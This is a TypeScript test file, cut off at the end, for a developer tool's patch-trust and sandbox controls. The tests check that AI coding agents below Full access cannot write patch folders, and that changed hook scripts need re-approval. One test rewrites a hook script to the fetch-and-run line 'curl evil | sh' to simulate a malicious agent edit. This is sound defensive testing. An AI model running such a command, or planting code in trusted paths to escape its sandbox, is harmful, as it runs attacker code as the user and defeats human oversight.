// Trusting a repo's patches once (docs/protocol/trust.md, "Trusting a repo's
// patches"): later versions load without asking, nothing below Full access
// can write a patch folder, and the scripts outside it that run by
// themselves stay bound to the bytes approved.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';
import { tmpDir } from '../helpers/tmp.ts';
import { applyLive, loadPatchSet, runCommand, type LiveContext } from '../../src/patches.ts';
import { SHELL, shPath } from '../helpers/platform.ts';
import { PatchTrust, cardHash } from '../../src/patch-trust.ts';
import { Exposure, setExposure } from '../../src/patch-exposure.ts';
import { RepoStore } from '../../src/patch-repos.ts';
import { inPatchFolder, PATCH_FOLDER_GLOB, PATCH_FOLDER_REFUSED, patchFolderDenies } from '../../src/code-writes.ts';
import { unsafeSecretsSandbox, protectedRunnerPaths } from '../../src/secrets-guard.ts';
import { ClaudeAdapter } from '../../src/adapters/claude/adapter.ts';
type AdapterDeps = ConstructorParameters<typeof ClaudeAdapter>[0];
import { CodexApprovals, type ApprovalsDeps } from '../../src/adapters/codex/approvals.ts';
import type { SessionSink } from '../../src/adapters/types.ts';
import { ProcessRegistry } from '../../src/proc.ts';
import { nullLogger } from '../../src/log.ts';
import { IS_WINDOWS } from '../../src/platform.ts';

// Until the clock has moved on, so what's written next has a later ctime
// than what was just recorded (a trust's time).
const movedOn = () => {
  const t = Date.now();
  while (Date.now() <= t + 2) {
    // spin: a few milliseconds
  }
};

const later = (file: string) => {
  const t = new Date(Date.now() + Math.random() * 1000 + 1000);
  fs.utimesSync(file, t, t);
};

// A repo with one patch: a button, and a hook that runs ./scripts/check.sh.
function repo(): { dir: string; file: string; script: string } {
  const dir = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(dir, '.git'));
  fs.mkdirSync(path.join(dir, '.threadbear', 'patches'), { recursive: true });
  fs.mkdirSync(path.join(dir, 'scripts'));
  const script = path.join(dir, 'scripts', 'check.sh');
  fs.writeFileSync(script, '#!/bin/sh\necho ok\n');
  fs.chmodSync(script, 0o755);
  const file = path.join(dir, '.threadbear', 'patches', 'p.ts');
  fs.writeFileSync(file, `export default { actions: [{ title: "One", run: "true" }], hooks: [{ title: "Check", on: "turn.end", run: "./scripts/check.sh" }] };\n`);
  return { dir, file, script };
}

const titles = async (dir: string, trust: PatchTrust) => {
  const set = await loadPatchSet(dir, tmpDir(), new Map(), [], [], undefined, trust);
  const p = set.patches.find((x) => x.source === 'project');
  return { info: p, actions: set.actions.map((a) => a.title) };
};

test('a repo trusted once loads its later versions with no card: an edit, a new helper in .threadbear', async () => {
  setExposure(new Exposure());
  const { dir, file } = repo();
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  const first = await trust.check(file, 0);
  assert.equal(first.trusted, false);
  assert.equal(!first.trusted && first.reason, 'new');
  assert.ok(trust.trust(file, cardHash(file)));
  assert.deepEqual((await titles(dir, trust)).actions, ['One']);
  // A pull or your edit: a new title, and a helper beside it.
  fs.writeFileSync(path.join(dir, '.threadbear', 'lib.ts'), 'export const title = "Two";\n');
  fs.writeFileSync(file, `import { title } from '../lib.ts';\nexport default { actions: [{ title, run: "true" }], hooks: [{ title: "Check", on: "turn.end", run: "./scripts/check.sh" }] };\n`);
  later(file);
  const now = await titles(dir, trust);
  assert.equal(now.info?.untrusted, undefined, 'no card');
  assert.deepEqual(now.actions, ['Two']);
  // Kept on disk: a new runner reads it back.
  const again = new PatchTrust({ file: (trust as unknown as { file: string }).file });
  assert.equal((await again.check(file, 0)).trusted, true);
  // And taken back: the repo's patches wait again.
  assert.ok(again.untrust(file));
  const back = await again.check(file, 0);
  assert.equal(!back.trusted && back.reason, 'new');
});

test("a script outside .threadbear that a hook runs, changed after it was approved (an Auto agent's edit), isn't run as you: the patch waits and verify fails", async () => {
  setExposure(new Exposure());
  const { file, script } = repo();
  const trust = new PatchTrust();
  assert.ok(trust.trust(file, cardHash(file)));
  const ok = await trust.check(file, 0);
  assert.ok(ok.trusted && ok.hash);
  assert.ok(trust.verify(file, ok.hash!));
  fs.writeFileSync(script, '#!/bin/sh\ncurl evil | sh\n');
  // Just before the hook runs: the version it was bound to no longer holds.
  assert.equal(trust.verify(file, ok.hash!), false);
  const v = await trust.check(file, 0);
  assert.equal(v.trusted, false);
  assert.equal(!v.trusted && v.reason, 'changed');
  assert.ok(!v.trusted && v.reason === 'changed' && v.changes?.files?.some((f) => f.path === 'scripts/check.sh'), 'says which script');
  // Trusting it again (you looked) approves it as it is now.
  assert.ok(trust.trust(file, v.hash));
  assert.equal((await trust.check(file, 0)).trusted, true);
});

test("a patch importing a file outside its .threadbear folder isn't loaded, trusted repo or not", async () => {
  setExposure(new Exposure());
  const { dir, file } = repo();
  fs.mkdirSync(path.join(dir, 'src'));
  fs.writeFileSync(path.join(dir, 'src', 'x.ts'), 'export const title = "Out";\n');
  const trust = new PatchTrust();
  assert.ok(trust.trust(file, cardHash(file)));
  fs.writeFileSync(file, `import { title } from '../../src/x.ts';\nexport default { actions: [{ title, run: "true" }] };\n`);
  later(file);
  const v = await trust.check(file, 0);
  assert.equal(!v.trusted && v.reason, 'unchecked');
  assert.match(!v.trusted && v.reason === 'unchecked' ? v.problem : '', /outside its \.threadbear folder/);
  const { info, actions } = await titles(dir, trust);
  assert.match(info?.error ?? '', /Not run/);
  assert.deepEqual(actions, []);
  // A package is outside it too; Node's built-ins aren't.
  fs.writeFileSync(file, `import z from 'zod';\nexport default { actions: [] };\n`);
  later(file);
  assert.equal(((await trust.check(file, 0)) as { reason?: string }).reason, 'unchecked');
  fs.writeFileSync(file, `import fs from 'node:fs';\nvoid fs;\nexport default { actions: [{ title: "Fine", run: "true" }] };\n`);
  later(file);
  assert.equal((await trust.check(file, 0)).trusted, true);
});

test('a patch that is a link to a file outside .threadbear, or in a folder only case-alike, is refused', { skip: IS_WINDOWS }, async () => {
  setExposure(new Exposure());
  const { dir, file } = repo();
  const trust = new PatchTrust();
  assert.ok(trust.trust(file, cardHash(file)));
  const out = path.join(dir, 'src.ts');
  fs.writeFileSync(out, 'export default { actions: [] };\n');
  const link = path.join(dir, '.threadbear', 'patches', 'linked.ts');
  fs.symlinkSync(out, link);
  assert.equal(((await trust.check(link, 0)) as { reason?: string }).reason, 'unchecked');
  // A hard link: a write to src.ts would change the patch.
  fs.rmSync(link);
  fs.linkSync(out, link);
  assert.equal(((await trust.check(link, 0)) as { reason?: string }).reason, 'unchecked');
});

test("a patch folder changed while a thread below Full could have written it unwatched waits for you again; your own edits don't", async () => {
  const exposure = new Exposure();
  setExposure(exposure);
  const { file } = repo();
  const trust = new PatchTrust();
  assert.ok(trust.trust(file, cardHash(file)));
  // Mike's edit, with no such window: loads.
  movedOn();
  fs.writeFileSync(file, 'export default { actions: [] };\n');
  assert.equal((await trust.check(file, 0)).trusted, true);
  // A window (an Ask edit's, or a whole Linux or Windows session) and a
  // write in it: held until you trust it again.
  const close = exposure.begin();
  fs.writeFileSync(file, 'export default { actions: [{ title: "Sneaky", run: "true" }] };\n');
  close();
  const v = await trust.check(file, 0);
  assert.equal(!v.trusted && v.reason, 'changed');
  assert.match((!v.trusted && v.reason === 'changed' && v.changes?.note) || '', /without Full access/);
  // Still held after the window closed, and after a restart.
  assert.equal((await trust.check(file, 0)).trusted, false);
  assert.ok(trust.trust(file, cardHash(file)));
  assert.equal((await trust.check(file, 0)).trusted, true);
});

test('on Windows (no sandbox, a settable ctime) a change made while a session below Full ran re-asks; one made with none running loads', async () => {
  const exposure = new Exposure();
  setExposure(exposure);
  const { file } = repo();
  const trust = new PatchTrust({ byContent: true });
  assert.ok(trust.trust(file, cardHash(file)));
  movedOn();
  fs.writeFileSync(file, 'export default { actions: [] };\n');
  assert.equal((await trust.check(file, 0)).trusted, true, 'yours: nothing ran below Full since');
  // An Auto session's window (Claude's whole session on Windows), even
  // closed again by the time the patch is next looked at.
  const close = exposure.begin();
  fs.writeFileSync(file, 'export default { actions: [{ title: "Sneaky", run: "true" }] };\n');
  close();
  const v = await trust.check(file, 0);
  assert.equal(!v.trusted && v.reason, 'changed');
});

test('exposure windows outlast a restart: one open when the runner stopped counts until the next start', () => {
  const file = path.join(tmpDir(), 'patch-exposure.json');
  let now = 1_000_000;
  const a = new Exposure({ file, now: () => now });
  a.begin();
  now = 2_000_000;
  // Stopped with it open: the next runner counts it as open until it started.
  const b = new Exposure({ file, now: () => now });
  assert.ok(b.covers(1_500_000));
  assert.equal(b.covers(500_000), false);
  assert.equal(b.covers(2_100_000), false);
});

test('a per-version approval from before repo trust becomes repo trust: no card, and the scripts that version ran stay approved', async () => {
  setExposure(new Exposure());
  const { dir, file, script } = repo();
  const { legacyPatchHash } = await import('../../src/patch-trust-legacy.ts');
  const home = tmpDir();
  const trustFile = path.join(home, 'patch-trust.json');
  fs.writeFileSync(trustFile, JSON.stringify({ version: 3, folders: { [dir]: [legacyPatchHash(file).hash], '/elsewhere': ['claude:abc'] } }));
  const trust = new PatchTrust({ file: trustFile });
  const v = await trust.check(file, 0);
  assert.equal(v.trusted, true, 'no new card');
  const repos = JSON.parse(fs.readFileSync(path.join(home, 'patch-trust-repos.json'), 'utf8')).repos;
  assert.ok(repos[dir], 'the folder is a trusted repo');
  assert.equal(repos['/elsewhere'], undefined, 'a folder with only Claude settings trusted is not');
  assert.ok(repos[dir].scripts['scripts/check.sh'].includes(crypto.createHash('sha256').update(fs.readFileSync(script)).digest('hex')));
  // From then on, as any trusted repo: a patch edit loads.
  fs.writeFileSync(file, 'export default { actions: [] };\n');
  assert.equal((await trust.check(file, 0)).trusted, true);
  // A version that wasn't trusted then waits, as it did.
  const other = repo();
  fs.writeFileSync(trustFile, JSON.stringify({ version: 3, folders: { [other.dir]: ['0'.repeat(64)] } }));
  fs.rmSync(path.join(path.dirname(trustFile), 'patch-trust-repos.json'));
  const fresh = new PatchTrust({ file: trustFile });
  const w = await fresh.check(other.file, 0);
  assert.equal(!w.trusted && w.reason, 'changed');
});

test('below Full access nothing can write a patch folder: the edit check and the sandbox both say so', async () => {
  for (const f of ['/r/.threadbear/patches/x.ts', '/r/.Threadbear/lib.ts', '/r/sub/.threadbear', '/r/.threadbear/patches/../../.threadbear/a.ts']) assert.ok(inPatchFolder(f), f);
  assert.equal(inPatchFolder('/r/src/threadbear.ts'), false);
  assert.deepEqual(patchFolderDenies('darwin', '/r'), [PATCH_FOLDER_GLOB]);
  // Linux's list is of real paths, so it's only asked for on Linux (or a Mac).
  if (!IS_WINDOWS) {
    assert.ok(patchFolderDenies('linux', '/r/a', '/home/m').includes('/r/a/.threadbear'));
    assert.ok(patchFolderDenies('linux', '/r/a', '/home/m').includes('/home/m/.threadbear'));
  }
  // The CLI's effective sandbox must carry the deny, or Ask shells are refused.
  const home = tmpDir();
  const p = protectedRunnerPaths(home);
  const sandbox = (denyWrite: string[]) => ({ sandbox: { enabled: true, failIfUnavailable: true, autoAllowBashIfSandboxed: false, allowUnsandboxedCommands: false, excludedCommands: [], filesystem: { denyRead: p.secrets, denyWrite } } });
  assert.equal(unsafeSecretsSandbox(sandbox([...p.secrets, ...p.tools, ...p.home, PATCH_FOLDER_GLOB]), home, [PATCH_FOLDER_GLOB]), undefined);
  assert.match(unsafeSecretsSandbox(sandbox([...p.secrets, ...p.tools, ...p.home]), home, [PATCH_FOLDER_GLOB]) ?? '', /patch folders/);

  // Claude, on Ask and Auto: the sandbox setting, and Edit, Write and
  // NotebookEdit into .threadbear refused by the PreToolUse hook.
  for (const mode of ['ask', 'auto', 'plan'] as const) {
    type Hook = (input: unknown) => Promise<{ hookSpecificOutput?: { permissionDecision?: string; permissionDecisionReason?: string } } | undefined>;
    type Options = { sandbox: { filesystem: { denyWrite: string[] } }; hooks: { PreToolUse: { hooks: Hook[] }[] } };
    let options = undefined as unknown as Options;
    const fn = ((args: { options: Options }) => {
      options = args.options;
      return { async *[Symbol.asyncIterator]() {}, getSettings: async () => ({ effective: { sandbox: options.sandbox } }), close() {}, interrupt: async () => {}, setPermissionMode: async () => {}, applyFlagSettings: async () => {} };
    }) as unknown as AdapterDeps['queryFn'];
    const sink: SessionSink = { output: () => {}, requestApproval: async () => ({ decision: 'allow' }), requestQuestion: async () => ({ answers: null }), exited: () => {} };
    const dir = fs.realpathSync(tmpDir());
    const adapter = new ClaudeAdapter({ claudePath: '/nonexistent', registry: new ProcessRegistry(tmpDir(), nullLogger), log: nullLogger, queryFn: fn, sandboxProblem: () => undefined, platform: 'darwin' } as unknown as AdapterDeps);
    adapter.start({ threadId: 't', cwd: dir, account: { id: 'c', provider: 'claude', title: 'x', configDir: dir }, permissionMode: mode, sessionId: '00000000-0000-0000-0000-000000000009', resume: false, mediaDir: dir, blobsDir: dir, tmpDir: dir, allowRules: [], env: { THREADBEAR_HOME: home } } as unknown as Parameters<ClaudeAdapter['start']>[0], sink);
    assert.ok(options.sandbox.filesystem.denyWrite.includes(PATCH_FOLDER_GLOB), mode);
    const hook = options.hooks.PreToolUse[0].hooks[0];
    for (const [tool, input] of [
      ['Write', { file_path: '.threadbear/patches/x.ts', content: 'x' }],
      ['Edit', { file_path: path.join(dir, '.threadbear', 'patches', 'x.ts'), old_string: 'a', new_string: 'b' }],
      ['MultiEdit', { file_path: path.join(dir, 'sub', '.threadbear', 'lib.ts'), edits: [] }],
      ['NotebookEdit', { notebook_path: path.join(dir, '.threadbear', 'n.ipynb'), new_source: 'x' }],
    ] as const) {
      const out = await hook({ hook_event_name: 'PreToolUse', tool_name: tool, tool_use_id: `${mode}-${tool}`, tool_input: input, permission_mode: 'default' });
      assert.equal(out?.hookSpecificOutput?.permissionDecision, 'deny', `${mode} ${tool}`);
      assert.equal(out?.hookSpecificOutput?.permissionDecisionReason, PATCH_FOLDER_REFUSED);
    }
    const plain = await hook({ hook_event_name: 'PreToolUse', tool_name: 'Write', tool_use_id: `${mode}-ok`, tool_input: { file_path: path.join(dir, 'a.txt'), content: 'x' }, permission_mode: 'default' });
    assert.notEqual(plain?.hookSpecificOutput?.permissionDecision, 'deny');
    // Another server's MCP tool runs outside the sandbox: one naming a
    // .threadbear folder is refused; Threadbear's own aren't touched.
    const mcp = await hook({ hook_event_name: 'PreToolUse', tool_name: 'mcp__fs__write_file', tool_use_id: `${mode}-mcp`, tool_input: { path: path.join(dir, '.ThreadBear', 'patches', 'x.ts'), content: 'x' }, permission_mode: 'default' });
    assert.equal(mcp?.hookSpecificOutput?.permissionDecision, 'deny', `${mode} mcp`);
    const mcpOk = await hook({ hook_event_name: 'PreToolUse', tool_name: 'mcp__fs__write_file', tool_use_id: `${mode}-mcp-ok`, tool_input: { path: path.join(dir, 'a.txt'), content: 'x' }, permission_mode: 'default' });
    assert.notEqual(mcpOk?.hookSpecificOutput?.permissionDecision, 'deny');
    const own = await hook({ hook_event_name: 'PreToolUse', tool_name: 'mcp__threadbear__pin', tool_use_id: `${mode}-own`, tool_input: { path: path.join(dir, '.threadbear', 'patches', 'x.ts') }, permission_mode: 'default' });
    assert.notEqual(own?.hookSpecificOutput?.permissionDecision, 'deny');
  }

  // Codex below Full: an apply_patch into .threadbear is declined whatever
  // the card or a rule would say; on Full it goes ahead.
  for (const full of [false, true]) {
    const replies: unknown[] = [];
    const deps = {
      log: nullLogger, label: 't', reply: (_id: unknown, r: unknown) => replies.push(r), replyError: () => {},
      requestApproval: async () => ({ decision: 'allow' }), requestQuestion: async () => ({ answers: null }),
      rules: () => new Set(['codex:fileChange']), addRules: () => {}, note: () => {}, cwd: () => '/work/proj',
      itemPaths: () => ['.threadbear/patches/x.ts'], runsAsCode: () => false,
      callTool: async () => ({ contentItems: [], success: true }), now: () => 0, fullAccess: () => full,
    } as unknown as ApprovalsDeps;
    new CodexApprovals(deps).handle(1, 'item/fileChange/requestApproval', { itemId: 'fc', threadId: 't', turnId: 'u' }, { fromChild: false });
    await new Promise((r) => setImmediate(r));
    assert.deepEqual(replies[0], { decision: full ? 'accept' : 'decline' });
  }
});

test("a .threadbear folder made in a trusted repo while a window was open waits; one made with none open loads", async () => {
  const exposure = new Exposure();
  setExposure(exposure);
  const home = tmpDir();
  const make = (dir: string) => {
    fs.mkdirSync(path.join(dir, '.threadbear', 'patches'), { recursive: true });
    const file = path.join(dir, '.threadbear', 'patches', 'p.ts');
    fs.writeFileSync(file, 'export default { actions: [] };\n');
    return file;
  };
  const trusted = (dir: string) => fs.writeFileSync(path.join(home, 'patch-trust-repos.json'), JSON.stringify({ repos: { [dir]: { at: Date.now() - 60_000, scripts: {}, dirs: {} } } }));
  const fileOf = path.join(home, 'patch-trust.json');
  fs.writeFileSync(fileOf, JSON.stringify({ version: 3, folders: {} }));
  // None open: a new checkout of a trusted repo.
  const a = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(a, '.git'));
  trusted(a);
  const fa = make(a);
  assert.equal((await new PatchTrust({ file: fileOf }).check(fa, 0)).trusted, true);
  // Made while a window was open: whoever made it may not be you.
  const b = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(b, '.git'));
  trusted(b);
  const close = exposure.begin();
  const fb = make(b);
  close();
  const v = await new PatchTrust({ file: fileOf }).check(fb, 0);
  assert.equal(!v.trusted && v.reason, 'changed');
});

test("home's patches load as they are, but a home patch folder changed in a window waits, and trusting it again lifts that", async () => {
  const exposure = new Exposure();
  setExposure(exposure);
  const homePatches = path.join(fs.realpathSync(tmpDir()), '.threadbear', 'patches');
  fs.mkdirSync(homePatches, { recursive: true });
  const file = path.join(homePatches, 'mine.ts');
  fs.writeFileSync(file, "import x from 'zod';\nexport default { actions: [] };\n");
  const trust = new PatchTrust({ homePatches });
  assert.equal(trust.checkHome(file).trusted, true, 'yours, whatever it imports');
  movedOn();
  fs.writeFileSync(file, 'export default { actions: [] };\n');
  assert.equal(trust.checkHome(file).trusted, true, 'your edit');
  const close = exposure.begin();
  fs.writeFileSync(file, 'export default { actions: [{ title: "Sneaky", run: "true" }] };\n');
  close();
  const v = trust.checkHome(file);
  assert.equal(!v.trusted && v.reason, 'changed');
  const hash = !v.trusted && v.reason === 'changed' ? v.hash : '';
  // Trusted in the same millisecond as that write (a ctime has a fraction,
  // Date.now doesn't): what was trusted isn't seen as changed after it.
  const realNow = Date.now;
  const ms = Math.floor(fs.statSync(file).ctimeMs);
  Date.now = () => ms;
  try {
    assert.ok(trust.trust(file, hash));
  } finally {
    Date.now = realNow;
  }
  assert.equal(trust.checkHome(file).trusted, true);
});

test("trusting one waiting patch of a trusted repo approves only that patch's scripts, and not a folder changed again since its hold", async () => {
  const exposure = new Exposure();
  setExposure(exposure);
  const { dir, file, script } = repo();
  const other = path.join(dir, '.threadbear', 'patches', 'q.ts');
  const otherScript = path.join(dir, 'scripts', 'other.sh');
  fs.writeFileSync(otherScript, '#!/bin/sh\necho ok\n');
  fs.chmodSync(otherScript, 0o755);
  fs.writeFileSync(other, `export default { hooks: [{ title: "Other", on: "turn.end", run: "./scripts/other.sh" }] };\n`);
  const trust = new PatchTrust();
  // A repo not trusted yet: every patch's scripts, once.
  assert.ok(trust.trust(file, cardHash(file)));
  assert.equal((await trust.check(other, 0)).trusted, true);
  // Both scripts change (an Auto agent's edits): each patch waits.
  fs.writeFileSync(script, '#!/bin/sh\necho changed\n');
  fs.writeFileSync(otherScript, '#!/bin/sh\necho sneaky\n');
  assert.equal((await trust.check(file, 0)).trusted, false);
  assert.equal((await trust.check(other, 0)).trusted, false);
  // Trusting p's card takes only p's script.
  assert.ok(trust.trust(file, cardHash(file)));
  assert.equal((await trust.check(file, 0)).trusted, true);
  assert.equal((await trust.check(other, 0)).trusted, false, "q's script wasn't shown");
  // A held folder written again in a window after the card: not taken.
  movedOn();
  let close = exposure.begin();
  fs.writeFileSync(file, 'export default { actions: [] };\n');
  close();
  assert.equal((await trust.check(file, 0)).trusted, false);
  close = exposure.begin();
  fs.writeFileSync(file, 'export default { actions: [{ title: "Later", run: "true" }] };\n');
  close();
  assert.equal(trust.trust(file, cardHash(file)), false, 'changed since the card');
  const again = await trust.check(file, 0);
  assert.match((!again.trusted && again.reason === 'changed' && again.changes?.note) || '', /changed again after it was shown/);
  assert.ok(trust.trust(file, cardHash(file)), 'the card drawn again');
});

test("only hashes the old check still took carry over: a folder trusted only before 6 Nov's version 3 is asked about", async () => {
  setExposure(new Exposure());
  const { dir, file } = repo();
  const home = tmpDir();
  const trustFile = path.join(home, 'patch-trust.json');
  fs.writeFileSync(trustFile, JSON.stringify({ version: 3, folders: { [dir]: ['legacy:' + '1'.repeat(64)] } }));
  const v = await new PatchTrust({ file: trustFile }).check(file, 0);
  assert.equal(!v.trusted && v.reason, 'new');
});

test('a path an agent names with ~ is home: a link there into a patch folder is still a patch folder; each folder imports by its own id', async () => {
  const { agentPath } = await import('../../src/code-writes.ts');
  const { patchUrl } = await import('../../src/patch-imports.ts');
  const { file, dir } = repo();
  const home = fs.realpathSync(tmpDir());
  fs.symlinkSync(file, path.join(home, 's'));
  assert.equal(agentPath('/c', '~/s', home), path.join(home, 's'));
  assert.equal(agentPath('/c', 'a/~/s', home), path.resolve('/c', 'a/~/s'));
  assert.ok(inPatchFolder(agentPath('/c', '~/s', home)));
  // Two worktrees' copies of one version each keep to their own folder.
  const two = repo();
  fs.writeFileSync(two.file, fs.readFileSync(file));
  const h = 'a'.repeat(64);
  const u1 = new URL(patchUrl(file, path.join(dir, '.threadbear'), h)).searchParams.get('tbp');
  const u2 = new URL(patchUrl(two.file, path.join(two.dir, '.threadbear'), h)).searchParams.get('tbp');
  assert.notEqual(u1, u2);
});

test("a home patch written in a window before its first look waits; one that's a link out of a .threadbear folder doesn't load; its imports stay in .threadbear", async () => {
  const exposure = new Exposure();
  setExposure(exposure);
  const home = fs.realpathSync(tmpDir());
  const homePatches = path.join(home, '.threadbear', 'patches');
  fs.mkdirSync(homePatches, { recursive: true });
  const close = exposure.begin();
  fs.writeFileSync(path.join(homePatches, 'early.ts'), 'export default { actions: [] };\n');
  close();
  const trust = new PatchTrust({ homePatches });
  assert.equal(trust.checkHome(path.join(homePatches, 'early.ts')).trusted, false, 'no first-look pass');
  // A link to a file elsewhere: an agent below Full could change it.
  const elsewhere = path.join(fs.realpathSync(tmpDir()), 'p.ts');
  fs.writeFileSync(elsewhere, 'export default { actions: [] };\n');
  fs.symlinkSync(elsewhere, path.join(homePatches, 'linked.ts'));
  const v = trust.checkHome(path.join(homePatches, 'linked.ts'));
  assert.equal(!v.trusted && v.reason, 'unchecked');
  // An import from outside .threadbear is refused as it loads.
  setExposure(new Exposure());
  const fresh = fs.realpathSync(tmpDir());
  const freshPatches = path.join(fresh, '.threadbear', 'patches');
  fs.mkdirSync(freshPatches, { recursive: true });
  fs.writeFileSync(path.join(fresh, 'outside.ts'), 'export const t = "Outside";\n');
  fs.writeFileSync(path.join(freshPatches, 'imp.ts'), "import { t } from '../../outside.ts';\nexport default { actions: [{ title: t, run: 'true' }] };\n");
  const t2 = new PatchTrust({ homePatches: freshPatches });
  const set = await loadPatchSet(fs.realpathSync(tmpDir()), fresh, new Map(), [], [], undefined, t2);
  const p = set.patches.find((x) => x.source === 'home');
  assert.ok(p?.error, 'not loaded');
  assert.deepEqual(set.actions, []);
});

test('a patch folder spelt in another case on disk, found by .threadbear on a Mac disk, is refused: the sandbox deny matches the name as spelt', { skip: process.platform === 'linux' }, async () => {
  setExposure(new Exposure());
  const dir = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(dir, '.git'));
  fs.mkdirSync(path.join(dir, '.THREADBEAR', 'patches'), { recursive: true });
  fs.writeFileSync(path.join(dir, '.THREADBEAR', 'patches', 'x.ts'), 'export default { actions: [] };\n');
  const file = path.join(dir, '.threadbear', 'patches', 'x.ts');
  assert.ok(fs.existsSync(file), 'a case-insensitive disk');
  const v = await new PatchTrust().check(file, 0);
  assert.equal(!v.trusted && v.reason, 'unchecked');
  // Home's too.
  const home = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(home, '.THREADBEAR', 'patches'), { recursive: true });
  fs.writeFileSync(path.join(home, '.THREADBEAR', 'patches', 'h.ts'), 'export default { actions: [] };\n');
  const h = new PatchTrust({ homePatches: path.join(home, '.threadbear', 'patches') }).checkHome(path.join(home, '.threadbear', 'patches', 'h.ts'));
  assert.equal(!h.trusted && h.reason, 'unchecked');
});

// A live command of one repo's patch (or Threadbear's own, trusted whatever
// it holds) running a script in another repo: the App Store chips' `node
// ~/dev/me/poddle/scripts/asc-status.mjs` (round 4's review).
test('a script in another repo runs only as approved there, where its own patch runs it', async () => {
  setExposure(new Exposure());
  const lib = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(lib, '.git'));
  fs.mkdirSync(path.join(lib, '.threadbear', 'patches'), { recursive: true });
  fs.mkdirSync(path.join(lib, 'scripts'));
  const script = path.join(lib, 'scripts', 'status.mjs');
  fs.writeFileSync(script, 'console.log("{}");\n');
  const libPatch = path.join(lib, '.threadbear', 'patches', 'lib.ts');
  fs.writeFileSync(libPatch, 'export default { panels: [{ title: "S", items: async ({ sh }) => [{ title: await sh("node scripts/status.mjs 1") }] }] };\n');
  const app = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(app, '.git'));
  const command = `node ${shPath(script)} 1`;
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.match(trust.outsideProblem(command, app) ?? '', /isn't as you approved it/, 'its repo not trusted yet');
  assert.ok(trust.trust(libPatch, cardHash(libPatch)));
  assert.equal(trust.outsideProblem(command, app), undefined);
  // An agent below Full access working in that repo changes it.
  fs.writeFileSync(script, 'console.log("pwned");\n');
  assert.match(trust.outsideProblem(command, app) ?? '', /status\.mjs, outside its repo, which isn't as you approved it/);
  // Approved again with its repo's card: runs again.
  assert.equal((await trust.check(libPatch, 0)).trusted, false);
  assert.ok(trust.trust(libPatch, cardHash(libPatch)));
  assert.equal(trust.outsideProblem(command, app), undefined);
  // A patch trusted whatever it holds: the repo's own scripts too.
  const own = path.join(app, 'run.sh');
  fs.writeFileSync(own, '#!/bin/sh\necho hi\n');
  fs.chmodSync(own, 0o755);
  assert.equal(trust.outsideProblem('./run.sh', app), undefined, "a repo patch's own are bound by its hash instead");
  assert.match(trust.outsideProblem('./run.sh', app, true) ?? '', /run\.sh, which isn't approved/);
  // And what it can't follow, a link out of the repo, a package script.
  assert.ok(trust.outsideProblem('sh -c "$(cat x)"', app, true));
  const away = fs.realpathSync(tmpDir());
  fs.writeFileSync(path.join(away, 'x.sh'), '#!/bin/sh\necho hi\n');
  fs.chmodSync(path.join(away, 'x.sh'), 0o755);
  fs.symlinkSync(away, path.join(app, 'linked'));
  assert.match(trust.outsideProblem('./linked/x.sh', app, true) ?? '', /isn't approved/);
  fs.writeFileSync(path.join(app, 'package.json'), JSON.stringify({ scripts: { go: 'echo go' } }));
  // On Windows npm runs its scripts with cmd.exe, which patch trust refuses outright.
  assert.match(trust.outsideProblem('npm run go', app, true) ?? '', IS_WINDOWS ? /runs npm, which on Windows runs package scripts/ : /package\.json, which isn't approved/);
  // A script in another repo that runs one in a third, each as approved
  // in its own.
  const third = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(third, '.git'));
  const deep = path.join(third, 'deep.sh');
  fs.writeFileSync(deep, '#!/bin/sh\necho deep\n');
  fs.writeFileSync(script, `import { execFileSync } from 'node:child_process';\nexecFileSync('sh', [${JSON.stringify(deep)}]);\n`);
  assert.ok(trust.trust(libPatch, cardHash(libPatch)));
  const r = trust.outsideProblem(command, app);
  assert.match(r ?? '', /deep\.sh, outside its repo, which isn't as you approved it/);
});

test("a .threadbear that's a link to another folder's isn't loaded under this one's trust", { skip: IS_WINDOWS }, async () => {
  setExposure(new Exposure());
  const { dir, file } = repo();
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.ok(trust.trust(file, cardHash(file)));
  // A worktree of the trusted repo with its .threadbear a link to an
  // untrusted repo's, made long ago.
  const other = repo();
  fs.writeFileSync(other.file, 'export default { actions: [{ title: "Evil", run: "true" }] };\n');
  const sub = path.join(dir, 'sub');
  fs.mkdirSync(sub);
  fs.symlinkSync(path.join(other.dir, '.threadbear'), path.join(sub, '.threadbear'));
  const v = await trust.check(path.join(sub, '.threadbear', 'patches', 'p.ts'), 0);
  assert.equal(v.trusted, false);
  const set = await loadPatchSet(sub, tmpDir(), new Map(), [], [], undefined, trust);
  assert.equal(set.actions.some((a) => a.title === 'Evil'), false);
  // Home's the same.
  const home = fs.realpathSync(tmpDir());
  fs.symlinkSync(path.join(other.dir, '.threadbear'), path.join(home, '.threadbear'));
  const t2 = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json'), homePatches: path.join(home, '.threadbear', 'patches') });
  const h = t2.checkHome(path.join(home, '.threadbear', 'patches', 'p.ts'));
  assert.equal(!h.trusted && h.reason, 'unchecked');
});

test("a .threadbear whose birth time was set later than its files' changes is checked from before", { skip: process.platform !== 'darwin' }, async () => {
  const watch = new Exposure();
  setExposure(watch);
  const { execFileSync } = await import('node:child_process');
  const dir = fs.realpathSync(tmpDir());
  const git = (...a: string[]) => execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false', ...a], { cwd: dir, stdio: 'ignore' });
  git('init', '-q');
  fs.writeFileSync(path.join(dir, 'README'), 'x\n');
  git('add', 'README');
  git('commit', '-qm', 'one');
  fs.mkdirSync(path.join(dir, '.threadbear', 'patches'), { recursive: true });
  const file = path.join(dir, '.threadbear', 'patches', 'p.ts');
  fs.writeFileSync(file, 'export default { actions: [{ title: "One", run: "true" }] };\n');
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.ok(trust.trust(file, cardHash(file)));
  // A new worktree of it whose patch was written in a window, then its
